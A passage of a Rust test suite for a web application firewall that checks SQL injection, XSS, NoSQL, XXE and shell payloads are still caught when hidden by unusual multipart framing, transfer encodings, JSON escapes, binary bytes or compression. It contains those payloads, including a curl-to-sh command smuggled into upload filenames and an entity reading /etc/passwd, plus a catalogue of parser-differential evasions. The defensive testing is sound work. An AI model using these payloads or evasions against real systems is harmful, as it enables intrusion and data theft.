//! Request bodies that a backend accepts must not hide a payload from the WAF by their framing.

use std::io::Write as _;

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, URL_SAFE};
use haldir_core::{WafConfig, WafFinding, WafFindingKind, WafRequestView, inspect_request};

const SQLI: &str = "' UNION SELECT password FROM users-- -";
const SQL: Option<WafFindingKind> = Some(WafFindingKind::SyntacticSqli);

fn inspect(content_type: &str, body: &[u8]) -> Option<WafFinding> {
    let cfg = WafConfig { enabled: true, ..WafConfig::default() };
    inspect_request(&cfg, &WafRequestView {
        method: "POST",
        path: "/upload",
        query: None,
        headers: &[("Content-Type", content_type)],
        body: Some(body),
        is_http10: false,
    })
}

fn multipart(body: &str) -> Option<WafFinding> {
    inspect("multipart/form-data; boundary=B", body.as_bytes())
}

fn json(body: &str) -> Option<WafFindingKind> {
    inspect("application/json", body.as_bytes()).map(|f| f.kind)
}

/// Asserts the finding kind of every case and names all that differ, not only the first.
fn assert_all(want: Option<WafFindingKind>, cases: &[(&str, Option<WafFindingKind>)]) {
    let wrong: Vec<_> = cases.iter().filter(|(_, got)| *got != want).collect();
    assert!(wrong.is_empty(), "expected {want:?}, got {wrong:?}");
}

/// One field part, from its delimiter line to the end of its value.
fn field(delimiter: &str, value: &str) -> String {
    format!("{delimiter}\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n{value}\r\n")
}

#[test]
fn unusual_multipart_boundaries_do_not_hide_fields() {
    let kind = |ct: &str, body: String| inspect(ct, body.as_bytes()).map(|f| f.kind);
    let plain = "multipart/form-data; boundary=B";
    let attack = field("--B", SQLI);
    let long = "b".repeat(129);
    assert_all(SQL, &[
        ("control", kind(plain, format!("{attack}--B--"))),
        ("line that only starts like the delimiter", kind(plain, format!("--Bx\r\n{attack}--B--"))),
        ("delimiter inside a preamble line", kind(plain, format!("see --B\r\n{attack}--B--"))),
        ("space after the delimiter", kind(plain, field("--B ", SQLI) + "--B--")),
        ("129-byte boundary", kind(
            &format!("multipart/form-data; boundary={long}"), field(&format!("--{long}"), SQLI),
        )),
        ("quoted boundary with a semicolon", kind(
            "multipart/form-data; boundary=\"a;b\"", field("--a;b", SQLI) + "--a;b--",
        )),
        ("no boundary parameter", kind("multipart/form-data", format!("{attack}--B--"))),
        ("no delimiter in the body", kind(plain, SQLI.to_owned())),
        ("delimiter text inside the value", kind(plain, field("--B", &format!("--B {SQLI}")))),
        // To Go a bare LF does not start a delimiter here, so the value goes on until `\r\n--B--`.
        ("part without an empty line", kind(plain, field("--B", &format!("1\n--B\r\n{SQLI}")) + "--B--")),
        ("text behind a closing delimiter", kind(plain, field("--B", &format!("1\n--B--\r\n{SQLI}")) + "--B--")),
        // PHP reads parts until the end of the body, also behind a closing delimiter.
        ("part behind a closing delimiter", kind(plain, format!("{}--B--\r\n{attack}--B--", field("--B", "1")))),
    ]);
}

#[test]
fn only_a_part_that_is_a_file_upload_may_skip_the_text_checks() {
    let part = |headers: &str| {
        multipart(&format!("--B\r\n{headers}\r\nContent-Type: image/png\r\n\r\n{SQLI}\r\n--B--")).map(|f| f.kind)
    };
    assert_all(SQL, &[
        ("no filename", part("Content-Disposition: form-data; name=\"q\"")),
        ("empty filename", part("Content-Disposition: form-data; name=\"q\"; filename=\"\"")),
        ("filename in a second disposition", part(
            "Content-Disposition: form-data; name=\"q\"\r\nContent-Disposition: form-data; name=\"q\"; filename=\"a.png\"",
        )),
    ]);
    // A real upload, and the empty part browsers send for an unused file input.
    assert_eq!(part("Content-Disposition: form-data; name=\"f\"; filename=\"a.png\""), None);
    assert_eq!(multipart(
        "--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"\"\r\nContent-Type: application/octet-stream\r\n\r\n\r\n--B--\r\n",
    ), None);
}

/// In each case, except where noted, at least one of Go 1.27, Django 5.2, Starlette 1.10, Bun 1.5 and
/// @fastify/busboy was seen handing the payload to the application as an ordinary field.
#[test]
fn a_part_that_only_some_backends_take_for_a_file_is_checked_as_text() {
    let kind = |ct: &str, body: String| inspect(ct, body.as_bytes()).map(|f| f.kind);
    let plain = "multipart/form-data; boundary=B";
    let image = |disposition: &str, value: &str| {
        format!("--B\r\nContent-Disposition: {disposition}\r\nContent-Type: image/png\r\n\r\n{value}\r\n")
    };
    let with = |params: &str| kind(plain, image(&format!("form-data; name=\"q\"{params}"), SQLI) + "--B--");
    let file = "form-data; name=\"f\"; filename=\"a.png\"";
    let after = |before: &str| kind(plain, format!("{before}{}--B--", image(file, SQLI)));
    let inside = |ct: &str, delimiter: &str| {
        let hidden = format!("\u{1}{delimiter}\r\nX: -- it's\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n{SQLI}");
        kind(ct, image(file, &hidden) + "--B--")
    };
    assert_all(SQL, &[
        // The header names a file for one parser and none for another.
        ("filename* empties the name", with("; filename=\"a.png\"; filename*=UTF-8''")),
        ("filename*0 empties the name", with("; filename=\"a.png\"; filename*0=\"\"")),
        ("second filename without a value", with("; filename=\"a.png\"; filename")),
        ("filename* on a folded line", with("; filename=\"a.png\"\r\n ;filename*=UTF-8''")),
        ("filename in angle brackets", with("; filename=<>")),
        ("backslashes before a quote", with("; x=\"\\\\\"; filename=\"a.png\"")),
        ("double quote in single quotes", with("; x='\"'; filename=\"a.png\"; y=\"")),
        ("filename before the name", kind(plain, image("filename=\"a.png\"; name=\"q\"", SQLI) + "--B--")),
        // Not seen in those five: PHP keeps the blank in the key and stops at NUL (from memory).
        ("blank before the equals sign", with("; filename =\"a.png\"")),
        ("NUL before the filename", with("\0; filename=\"a.png\"")),
        // The part starts or ends somewhere else for one of the parsers.
        ("bare LF before the delimiter", after(&format!("{}\n", field("--B", "1").trim_end()))),
        // Not seen in those five: PHP and Tomcat read headers on to the next empty line (from memory).
        ("previous part without an empty line", after("--B\r\nContent-Disposition: form-data; name=\"q\"\r\nX: \r\n")),
        ("blank behind the delimiter", kind(plain, field("--B", "1") + &image(file, SQLI).replacen("--B", "--B ", 1))),
        ("delimiter inside a line", inside(plain, "--B")),
        ("delimiter inside a line, more text behind it", inside(plain, "--Bx")),
        ("last of two boundaries counts", inside("multipart/form-data; boundary=B; boundary=A", "\r\n--A")),
        ("boundary* counts", inside("multipart/form-data; boundary=B; boundary*=UTF-8''A", "\r\n--A")),
        ("boundary only seen inside a header", kind(
            "multipart/form-data; boundary=B; boundary=A",
            format!("--B\r\nX: --A\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n1\r\n{}--B--\r\n--A--", image(file, SQLI)),
        )),
    ]);
}

#[test]
fn a_json_label_does_not_exempt_a_form_field() {
    let part = |disposition: &str, value: &str| {
        multipart(&format!("--B\r\n{disposition}\r\nContent-Type: application/json\r\n\r\n{value}\r\n--B--")).map(|f| f.kind)
    };
    let name = "Content-Disposition: form-data; name=\"q\"";
    assert_all(SQL, &[
        ("payload as an object key", part(name, &format!("{{\"{SQLI}\":1}}"))),
        ("payload across two strings", part(name, "[\"' UNION/*\",\"*/SELECT password FROM users-- -\"]")),
    ]);
    assert_eq!(part(name, r#"{"title":"L'offerta","n":[1,2],"note":"It's a -- b; select one"}"#), None);
}

#[test]
fn headers_that_backends_split_differently_are_checked_as_a_whole() {
    let shell = "a.jpg|curl http://198.51.100.1/x|sh";
    for headers in [
        format!("Content-Disposition: form-data; name=\"f\"; x='; filename=\"{shell}\""),
        format!("Content-Disposition: form-data; name=\"f\";\r\n filename=\"{shell}\""),
    ] {
        let found = multipart(&format!("--B\r\n{headers}\r\nContent-Type: image/jpeg\r\n\r\nx\r\n--B--"));
        assert_eq!(found.map(|f| (f.kind, f.location)), Some((WafFindingKind::SyntacticShell, "multipart:header")), "{headers}");
    }
}

/// Bytes of a real file are not text, so uploads as common clients write them must stay skipped.
#[test]
fn uploads_of_common_clients_are_still_skipped() {
    let png = format!("\u{1}PNG\r\n\u{1a}\n\0{SQLI}\r\n");
    for (client, content_type, before, headers) in [
        ("Chrome", "multipart/form-data; boundary=----WebKitFormBoundaryAb1", "",
            "Content-Disposition: form-data; name=\"f\"; filename=\"it's; a%22 (1).png\"\r\nContent-Type: image/png"),
        (".NET", "multipart/form-data; boundary=\"5f0c-1\"", "",
            "Content-Type: image/png\r\nContent-Disposition: form-data; name=f; filename=a.png; filename*=utf-8''a.png"),
        ("Dart", "multipart/form-data; boundary=dart-http-boundary-a+B", "",
            "content-type: application/octet-stream\r\ncontent-disposition: form-data; name=\"f\"; filename=\"a.png\""),
        ("Apache HttpClient", "multipart/form-data; boundary=Xy_z-1; charset=UTF-8", "",
            "Content-Disposition: form-data; name=\"f\"; filename=\"a.png\"\r\nContent-Type: image/png\r\nContent-Transfer-Encoding: binary"),
        ("leading CRLF", "multipart/form-data; boundary=\"----=_Part_0_1.2\"", "\r\n",
            "Content-Disposition: form-data; name=\"f\";filename=\"\u{5199}.png\";"),
    ] {
        let boundary = content_type.split("boundary=").nth(1).and_then(|b| b.split(';').next()).unwrap().trim_matches('"');
        let body = format!(
            "{before}{}{}--{boundary}\r\n{headers}\r\n\r\n{png}\r\n--{boundary}--\r\n",
            field(&format!("--{boundary}"), "a line\r\n"), field(&format!("--{boundary}"), ""),
        );
        assert_eq!(inspect(content_type, body.as_bytes()), None, "{client}");
    }
}

#[test]
fn unusual_part_headers_do_not_hide_the_value() {
    let lf = format!("--B\r\nContent-Disposition: form-data; name=\"q\"\n\n{SQLI}\r\n\r\nz\r\n--B--");
    let mut non_utf8 = b"--B\r\nContent-Disposition: form-data; name=\"q\"\r\nX-A: \xff\r\n\r\n".to_vec();
    non_utf8.extend_from_slice(SQLI.as_bytes());
    non_utf8.extend_from_slice(b"\r\n--B--");
    assert_all(SQL, &[
        ("bare LF ends the headers", multipart(&lf).map(|f| f.kind)),
        ("byte that is not UTF-8", inspect("multipart/form-data; boundary=B", &non_utf8).map(|f| f.kind)),
    ]);
}

/// Django and formidable decode `base64` parts, and Go decodes `quoted-printable` ones, before the
/// application sees them.
#[test]
fn a_transfer_encoding_does_not_hide_the_value_of_a_part() {
    let part = |headers: &str, value: &str| {
        multipart(&format!(
            "--B\r\nContent-Disposition: form-data; name=\"q\"{headers}\r\n\r\n{value}\r\n--B--"
        )).map(|f| f.kind)
    };
    let b64 = STANDARD.encode(SQLI);
    let wrapped = b64.as_bytes().chunks(8).map(|c| String::from_utf8_lossy(c)).collect::<Vec<_>>().join("\r\n");
    let base64 = "\r\nContent-Transfer-Encoding: base64";
    let quoted = "\r\nContent-Transfer-Encoding: quoted-printable";
    let qp = "=27 =55NION =53EL=\r\nECT password FR=\nOM users-- -";
    let sqli_json = STANDARD.encode("{\"q\":\"' \\u0055NION \\u0053ELECT password FROM users-- -\"}");
    let png = STANDARD.encode(format!("\u{1}PNG\0{SQLI}"));
    assert_all(SQL, &[
        ("base64", part(base64, &b64)),
        ("base64 in lines", part(base64, &wrapped)),
        // Python skips every byte that is not in the alphabet.
        ("base64 with foreign bytes", part(base64, &b64.replace('I', "I*-_"))),
        ("text behind the padding", part(base64, &format!("{b64}garbage"))),
        // Node.js reads `-` and `_` as well, where Python skips them.
        ("URL-safe base64", part(base64, &URL_SAFE.encode(format!("??>?>>~~{SQLI}")))),
        ("base64 without its padding", part(base64, b64.trim_end_matches('='))),
        ("base64 name in capitals", part("\r\ncontent-transfer-encoding: BASE64 ", &b64)),
        ("second transfer encoding", part(&format!("\r\nContent-Transfer-Encoding: 8bit{base64}"), &b64)),
        ("base64 text upload", part(&format!("; filename=\"a.txt\"\r\nContent-Type: text/plain{base64}"), &b64)),
        // Decoding on behind the padding would add NUL bytes, and the file would count as binary.
        ("base64 text upload, more behind the padding", part(
            &format!("; filename=\"a.txt\"\r\nContent-Type: text/plain{base64}"), &format!("{b64}AAAAAAAAAAAA"),
        )),
        // Newer Python versions skip padding and read on, with the digits in front of it.
        ("text behind padding that is skipped", part(base64, &format!("YQ==AA{b64}"))),
        ("URL-safe digits behind padding that is skipped", part(base64, &format!("YQ==_-AA{b64}"))),
        // Werkzeug 1 decodes line by line and formidable chunk by chunk.
        ("base64 with padding in each line", part(base64, &format!("YQ==\r\nYWE=\r\n{b64}"))),
        ("URL-safe base64 with padding in each line", part(
            base64, &format!("YQ==\r\n{}", URL_SAFE.encode(format!("??>?>>~~{SQLI}"))),
        )),
        ("base64 JSON field", part(&format!("\r\nContent-Type: application/json{base64}"), &sqli_json)),
        ("quoted-printable", part(quoted, qp)),
        ("quoted-printable, folded header", part("\r\nContent-Transfer-Encoding:\r\n Quoted-Printable", qp)),
        ("binary bytes in an ordinary field", part(base64, &png)),
    ]);
    assert_all(None, &[
        ("harmless base64 field", part(base64, &STANDARD.encode("It's fine; select a size from the list"))),
        ("harmless quoted-printable field", part(quoted, "Prezzo 5 =E2=82=AC, taglia =3D M=\r\n o L")),
        ("base64 image", part(&format!("; filename=\"a.png\"\r\nContent-Type: image/png{base64}"), &b64)),
        ("base64 image without a type", part(&format!("; filename=\"a.png\"{base64}"), &png)),
        ("encoded text without the header", part("", &b64)),
        ("empty value", part(base64, "")),
        ("not base64 at all", part(base64, "=====")),
    ]);
    // Whatever is left of a value that the inspected prefix cuts off is decoded too.
    let long = STANDARD.encode(format!("{SQLI}{}", " A".repeat(9_000)));
    assert_eq!(part(base64, &long), SQL);
}

#[test]
fn every_multipart_field_inside_the_inspected_prefix_is_checked() {
    let body = format!("{}{}--B--", field("--B", "1").repeat(64), field("--B", SQLI));
    assert!(body.len() < WafConfig::default().inspect_post_body_bytes);
    assert_eq!(multipart(&body).map(|f| f.kind), SQL);
}

#[test]
fn a_semicolon_inside_a_quoted_parameter_does_not_cut_it_off() {
    let shell = "curl http://198.51.100.1/x|sh";
    for (param, location) in [("filename", "multipart:filename"), ("name", "multipart:name")] {
        for value in [format!("\"a.jpg;{shell}\""), format!("\"a\\\".jpg;{shell}\"")] {
            let body = format!(
                "--B\r\nContent-Disposition: form-data; x=1; {param}={value}\r\nContent-Type: image/jpeg\r\n\r\n\r\n--B--",
            );
            let got = multipart(&body).map(|f| (f.kind, f.location));
            assert_eq!(got, Some((WafFindingKind::SyntacticShell, location)), "{param}={value}");
        }
    }
}

#[test]
fn json_escapes_are_decoded_without_a_complete_and_flat_document() {
    let sqli = "' \\u0055NION \\u0053ELECT password FROM users-- -";
    let xss = "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e";
    let pad = "A".repeat(9000);
    let (open, close) = ("[".repeat(200), "]".repeat(200));
    let cut = format!("{{\"p\":\"{}\",\"q\":\"{sqli}", "A".repeat(8000));
    assert_all(SQL, &[
        ("control", json(&format!("{{\"q\":\"{sqli}\",\"p\":\"A\"}}"))),
        ("longer than the inspected prefix", json(&format!("{{\"q\":\"{sqli}\",\"p\":\"{pad}\"}}"))),
        ("string cut by the end of the prefix", json(&cut)),
        ("200 nested arrays", json(&format!("{{\"d\":{open}{close},\"q\":\"{sqli}\"}}"))),
        ("first of two equal keys", json(&format!("{{\"q\":\"{sqli}\",\"q\":\"1\"}}"))),
        ("in a multipart field", multipart(&format!(
            "--B\r\nContent-Disposition: form-data; name=\"q\"\r\nContent-Type: application/json\r\n\r\n{{\"q\":\"{sqli}\",\r\n--B--",
        )).map(|f| f.kind)),
    ]);
    assert_eq!(json(&format!("{{\"q\":\"{xss}\",\"p\":\"{pad}\"}}")), Some(WafFindingKind::SyntacticXss));
    assert_eq!(
        json(&format!("{{\"u\":{{\"\\u0024where\":\"1\"}},\"p\":\"{pad}\"}}")),
        Some(WafFindingKind::SyntacticNosqli),
    );
}

#[test]
fn text_that_is_only_labelled_as_json_is_still_checked_as_text() {
    assert_all(SQL, &[
        ("payload behind a string", json("\"x\" UNION SELECT password FROM users-- -")),
        ("payload behind an array", json(&format!("[\"x\"] {SQLI}"))),
        ("payload without any string", json("1 UNION SELECT password FROM users-- -")),
        ("single-quoted JSON5", json("{'q':'1','r':1 UNION SELECT password FROM users-- -}")),
    ]);
}

/// `request.json()` in Node.js, `json_decode` in PHP and Go read JSON under any label. `fetch` labels a
/// string as text, and curl as a form.
#[test]
fn json_under_another_label_does_not_hide_its_escapes() {
    let sqli = r#"{"q":"\u0027 \u0055NION \u0053ELECT password FROM users-- -"}"#;
    let kind = |label: &str, body: &[u8]| inspect(label, body).map(|f| f.kind);
    let form = "application/x-www-form-urlencoded";
    let binary = [sqli.as_bytes(), b"\x01\x02\x03\x04\xff"].concat();
    assert_all(SQL, &[
        ("text", kind("text/plain;charset=UTF-8", sqli.as_bytes())),
        ("no label", kind("", sqli.as_bytes())),
        ("form", kind(form, sqli.as_bytes())),
        ("old label", kind("text/json", sqli.as_bytes())),
        ("behind a mark and blanks", kind("text/plain", format!("\u{feff}\r\n {sqli}").as_bytes())),
        ("in an array", kind("text/plain", format!("[{sqli}]").as_bytes())),
        ("in front of other data", kind("text/plain", &binary)),
        ("a number", kind("text/plain", br#"{"id":"1 or 1=1"}"#)),
    ]);
    let xss = br#"{"q":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#;
    assert_eq!(kind("text/plain", xss), Some(WafFindingKind::SyntacticXss));
    assert_eq!(kind(form, br#"{"u":{"\u0024ne":1}}"#), Some(WafFindingKind::SyntacticNosqli));
    for text in [
        r#"{"title":"Scarpe da \"donna\"","note":"it\u0027s 38 or 39","url":"https:\/\/shop.test\/?a=1&b=2"}"#,
        r#"{"event":"view"}\n{"event":"click","path":"C:\\Users\\Anna"}"#,
        "[1] see below; {2} or 3",
        "\"M\" or 40, please",
    ] {
        assert_eq!(kind("text/plain", text.as_bytes()), None, "{text}");
        assert_eq!(kind(form, text.as_bytes()), None, "{text}");
    }
}

/// GraphQL sends JSON in `variables` of an address and in `operations` of an upload, webhooks send it
/// in `payload`, and shops keep it in cookies. The application decodes its escapes there as well.
#[test]
fn json_in_a_single_field_does_not_hide_its_escapes() {
    let percent = |text: &str| text.bytes().map(|b| format!("%{b:02X}")).collect::<String>();
    let kinds = |value: &str| {
        let cfg = WafConfig { enabled: true, ..WafConfig::default() };
        let get = |query: Option<&str>, headers: &[(&str, &str)]| {
            let req = WafRequestView { method: "GET", path: "/graphql", query, headers, body: None, is_http10: false };
            inspect_request(&cfg, &req).map(|f| f.kind)
        };
        let form = |body: String| inspect("application/x-www-form-urlencoded", body.as_bytes()).map(|f| f.kind);
        [
            ("query", get(Some(&format!("query=x&variables={}", percent(value))), &[])),
            ("cookie", get(None, &[("Cookie", &format!("a=b; filter={}", percent(value)))])),
            ("form", form(format!("payload={}&a=b", percent(value)))),
            ("form that is not encoded", form(format!("payload={value}"))),
            ("multipart", multipart(&(field("--B", value) + "--B--")).map(|f| f.kind)),
            ("JSON in JSON", json(&serde_json::json!({ "body": value }).to_string())),
        ]
    };
    assert_all(SQL, &kinds(r#"{"q":{"id":"\u0027 \u0055NION \u0053ELECT password FROM users-- -"}}"#));
    assert_all(SQL, &kinds(r#" ["a","\u0031 or 1=1"]"#));
    assert_all(Some(WafFindingKind::SyntacticXss), &kinds(r#"{"q":"\u003cimg src=x onerror=alert(1)\u003e"}"#));
    assert_all(Some(WafFindingKind::SyntacticNosqli), &kinds(r#"{"password":{"\u0024ne":null}}"#));
    for ordinary in [
        r#"{"name":"L\u2019offerta dell\u0027estate","size":"5\u0027 11\"","html":"\u003cp\u003eCiao\u003c/p\u003e"}"#,
        r#"{"query":"query($q: String = \"x\") {\n  search(q: $q) { id }\n}","variables":{"q":"rock \u0026 roll"}}"#,
        r#"{"path":"C:\\Users\\id","note":"a\nb; c \"or\" d","price":"\u20ac 5"}"#,
    ] {
        assert_all(None, &kinds(ordinary));
    }
}

#[test]
fn many_json_values_do_not_hide_the_other_strings() {
    let zeros = |n: usize| vec!["0"; n].join(",");
    assert_all(SQL, &[
        ("control", json(&format!("{{\"q\":\"{SQLI}\",\"z\":[0]}}"))),
        ("3000 numbers behind the string", json(&format!("{{\"q\":\"{SQLI}\",\"z\":[{}]}}", zeros(3000)))),
        ("2100 numbers before the string", json(&format!("[{},\"{SQLI}\"]", zeros(2100)))),
    ]);
}

#[test]
fn ordinary_bodies_stay_clean_wherever_the_prefix_is_cut() {
    let form = concat!(
        "------WebKitFormBoundaryx7\r\nContent-Disposition: form-data; name=\"id\"\r\n\r\n42\r\n",
        "------WebKitFormBoundaryx7\r\nContent-Disposition: form-data; name=\"sort\"\r\n\r\nprice asc; name desc\r\n",
        "------WebKitFormBoundaryx7\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n",
        "It's fine -- don't worry; \"see\" you at 5 & bring O'Brien\r\nSelect a size from the list\r\n",
        "------WebKitFormBoundaryx7\r\nContent-Disposition: form-data; name=\"file\"; filename=\"cat; it's (1).png\"\r\n",
        "Content-Type: image/png\r\n\r\n\u{1}\u{2}' OR 1=1-- -\r\n",
        "------WebKitFormBoundaryx7\r\nContent-Disposition: form-data; name=\"unused\"; filename=\"\"\r\n",
        "Content-Type: application/octet-stream\r\n\r\n\r\n------WebKitFormBoundaryx7--\r\n",
    );
    let ct = "multipart/form-data; boundary=----WebKitFormBoundaryx7";
    for end in 1..=form.len() {
        assert_eq!(inspect(ct, &form.as_bytes()[..end]), None, "{:?}", &form[..end]);
    }
    assert_eq!(inspect("multipart/form-data", b"--B\r\nContent-Disposition: form-data; name=\"id\"\r\n\r\n42\r\n--B--"), None);

    let doc = concat!(
        r#"{"title":"L'offerta \"Black Friday\"\nSelect a size; then order","html":"\u003cp\u003eIt's 5 \u20ac\u003c/p\u003e","#,
        r#""emoji":"\ud83d\ude00","path":"C:\\temp\\x","n":[1,-2.5e3,true,null],"d":{"k":"a -- b","or":"1=1"}}"#,
    );
    for end in 1..=doc.len() {
        assert_eq!(json(&doc[..end]), None, "{:?}", &doc[..end]);
    }
}

#[test]
fn compressed_bodies_are_not_read_as_text() {
    let mut state = 0x9E37_79B9_7F4A_7C15_u64;
    let mut flagged = Vec::new();
    for n in 0..1_000 {
        let mut body = vec![0x1f, 0x8b, 8, 0, 0, 0, 0, 0];
        while body.len() < 2_048 {
            state ^= state << 13;
            state ^= state >> 7;
            state ^= state << 17;
            body.extend_from_slice(&state.to_le_bytes());
        }
        if let Some(finding) = inspect("text/plain", &body) {
            flagged.push((n, finding.fingerprint));
        }
    }
    assert!(flagged.is_empty(), "{flagged:?}");
}

/// Bytes as compressed data has them, always the same for one `seed`.
fn noise(seed: u64, len: usize) -> Vec<u8> {
    let mut state = 0x9E37_79B9_7F4A_7C15_u64 ^ (seed << 20 | seed);
    let words = std::iter::repeat_with(|| {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        state.to_le_bytes()
    });
    words.take(len / 8).flatten().collect()
}

#[test]
fn binary_data_is_clean_under_every_label_that_clients_give_it() {
    let upload = |mime: &str, data: &[u8]| {
        let head = format!("--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.x\"\r\nContent-Type: {mime}\r\n\r\n");
        [head.as_bytes(), data, b"\r\n--B--\r\n"].concat()
    };
    let mut flagged = Vec::new();
    for seed in 1..400 {
        let data = noise(seed, 8_192);
        // An error report with a recording behind its header lines.
        let envelope = [b"{\"event_id\":\"9ec79c33\"}\n{\"type\":\"replay_recording\"}\n".as_slice(), &data].concat();
        for (label, body) in [
            ("text/plain", data.clone()),
            ("text/plain;charset=UTF-8", envelope),
            ("application/x-protobuf", data.clone()),
            // The label that Java, jQuery and curl give to data if nobody says what it is.
            ("application/x-www-form-urlencoded", data.clone()),
            ("application/offset+octet-stream", data.clone()),
            ("application/json", [b"\x1f\x8b\x08".as_slice(), &data].concat()),
            ("multipart/form-data; boundary=B", upload("application/x-data", &data)),
            ("multipart/form-data; boundary=B", upload("application/json", &data)),
        ] {
            flagged.extend(inspect(label, &body).map(|f| (seed, label, f.fingerprint)));
        }
    }
    assert!(flagged.is_empty(), "{flagged:?}");
}

/// Binary bytes around a payload, or inside it, do not switch the inspection off.
#[test]
fn a_payload_between_binary_bytes_is_found_where_a_backend_reads_it() {
    let around = |text: &str| [b"\x00\x01\x02\x03\xff".as_slice(), text.as_bytes(), b"\xff\x00\x01\x02\x03"].concat();
    let field = |value: &[u8]| {
        [b"--B\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n".as_slice(), value, b"\r\n--B--\r\n"].concat()
    };
    let split = b"1'/*\xff\x01*/or/*\x01\x02*/1/*\xff\x01*/=/**/1#";
    let trailing = [br#"{"q":"\u0027 UNION SELECT password FROM users-- -"}"#.as_slice(), &around("")].concat();
    let kind = |label: &str, body: &[u8]| inspect(label, body).map(|f| f.kind);
    assert_all(SQL, &[
        ("text", kind("text/plain", &around(SQLI))),
        ("protobuf", kind("application/x-protobuf", &around(SQLI))),
        ("text under a JSON label", kind("application/json", &around(SQLI))),
        ("JSON in front of other data, which Go and Java ignore", kind("application/json", &trailing)),
        ("form field", kind("application/x-www-form-urlencoded", &[b"id=".as_slice(), split].concat())),
        ("encoded form field", kind("application/x-www-form-urlencoded", b"id=1'/*%ff%01%02*/or/*%01%02*/1=1%23")),
        ("form field in compressed data", kind("application/x-www-form-urlencoded", &[&noise(1, 512), b"&id=1' or 1=1#&".as_slice(), &noise(2, 512)].concat())),
        ("part of a form", kind("multipart/form-data; boundary=B", &field(split))),
        // Text in Latin-1 has no control characters, so it is read as a whole.
        ("Latin-1", kind("text/plain", b"caf\xe9 1'/*\xe9*/or/*\xe9*/1=1#")),
        // Valid UTF-8 is text, whatever else is in it.
        ("control characters", kind("text/plain", b"\x01\x02\x03\x04 1'/*\x01*/or/*\x02*/1=1#")),
    ]);
}

#[test]
fn the_coding_of_a_body_does_not_hide_the_payload() {
    const GZIP: [u8; 66] = [
        0x1f, 0x8b, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0xff, 0xab, 0x56, 0x2a, 0x54, 0xb2, 0x52,
        0x52, 0x57, 0x08, 0xf5, 0xf3, 0xf4, 0xf7, 0x53, 0x08, 0x76, 0xf5, 0x71, 0x75, 0x0e, 0x51, 0x28,
        0x48, 0x2c, 0x2e, 0x2e, 0xcf, 0x2f, 0x4a, 0x51, 0x70, 0x0b, 0xf2, 0xf7, 0x55, 0x28, 0x2d, 0x4e,
        0x2d, 0x2a, 0xd6, 0xd5, 0x55, 0xd0, 0x55, 0xaa, 0x05, 0x00, 0x8a, 0x24, 0xdb, 0xba, 0x2e, 0x00,
        0x00, 0x00,
    ];
    let kind = |headers: &[(&str, &str)], body: &[u8]| {
        let cfg = WafConfig { enabled: true, ..WafConfig::default() };
        inspect_request(&cfg, &WafRequestView {
            method: "POST", path: "/api/search", query: None, headers, body: Some(body), is_http10: false,
        }).map(|f| f.kind)
    };
    let utf16 = |text: &str| {
        let units = std::iter::once(0xfeff).chain(text.encode_utf16());
        units.flat_map(u16::to_le_bytes).collect::<Vec<u8>>()
    };
    assert_eq!(kind(&[("Content-Type", "application/json"), ("Content-Encoding", "gzip")], &GZIP), SQL);
    let json = utf16(&format!("{{\"q\":\"{SQLI}\"}}"));
    assert_eq!(kind(&[("Content-Type", "application/json; charset=utf-16")], &json), SQL);
    let xml = utf16("<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>");
    assert_eq!(kind(&[("Content-Type", "application/xml")], &xml), Some(WafFindingKind::SyntacticXxe));
}

fn inspect_packed(content_type: &str, coding: &str, body: &[u8]) -> Option<WafFinding> {
    let cfg = WafConfig { enabled: true, inspect_post_body_bytes: 65_536, ..WafConfig::default() };
    inspect_request(&cfg, &WafRequestView {
        method: "POST",
        path: "/api/search",
        query: None,
        headers: &[("content-encoding", coding), ("content-type", content_type)],
        body: Some(body),
        is_http10: false,
    })
}

fn bare_deflate(data: &[u8], level: u32) -> Vec<u8> {
    let mut packer = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::new(level));
    packer.write_all(data).unwrap();
    packer.finish().unwrap()
}

fn zlib(data: &[u8], level: u32) -> Vec<u8> {
    let mut packer = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::new(level));
    packer.write_all(data).unwrap();
    packer.finish().unwrap()
}

fn gzip(data: &[u8], level: u32) -> Vec<u8> {
    let mut packer = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::new(level));
    packer.write_all(data).unwrap();
    packer.finish().unwrap()
}

#[test]
fn each_packing_that_a_backend_unpacks_is_read() {
    let json = format!("{{\"q\":\"{SQLI}\"}}");
    let form = "page=1&q=%27+UNION+SELECT+password+FROM+users--+-";
    let field = field("--B", SQLI) + "--B--";
    let kind = |mime: &str, coding: &str, body: &[u8]| inspect_packed(mime, coding, body).map(|f| f.kind);
    let as_json = |coding: &str, body: &[u8]| kind("application/json", coding, body);
    // A gzip file may name itself in its header, and may have several members.
    let named = {
        let named = flate2::GzBuilder::new().filename("a.json").comment("c").extra(vec![7; 300]);
        let mut packer = named.write(Vec::new(), flate2::Compression::best());
        packer.write_all(json.as_bytes()).unwrap();
        packer.finish().unwrap()
    };
    let (front, back) = json.as_bytes().split_at(20);
    let members = [gzip(front, 9), gzip(b"", 9), gzip(back, 9)].concat();
    let long = format!("{{\"list\":[{}],\"q\":\"{SQLI}\"}}", "10482,".repeat(9_000) + "1");
    let cut = gzip((json.clone() + &"\n10482 ordinary".repeat(500)).as_bytes(), 9);
    assert_all(SQL, &[
        ("gzip", as_json("gzip", &gzip(json.as_bytes(), 9))),
        ("without compression", as_json("gzip", &gzip(json.as_bytes(), 0))),
        ("old name in capitals", as_json("X-GZIP", &gzip(json.as_bytes(), 6))),
        ("list of codings", as_json("identity, gzip", &gzip(json.as_bytes(), 6))),
        ("header fields", as_json("gzip", &named)),
        ("several members", as_json("gzip", &members)),
        ("deflate as zlib", as_json("deflate", &zlib(json.as_bytes(), 6))),
        ("bare deflate", as_json("deflate", &bare_deflate(json.as_bytes(), 6))),
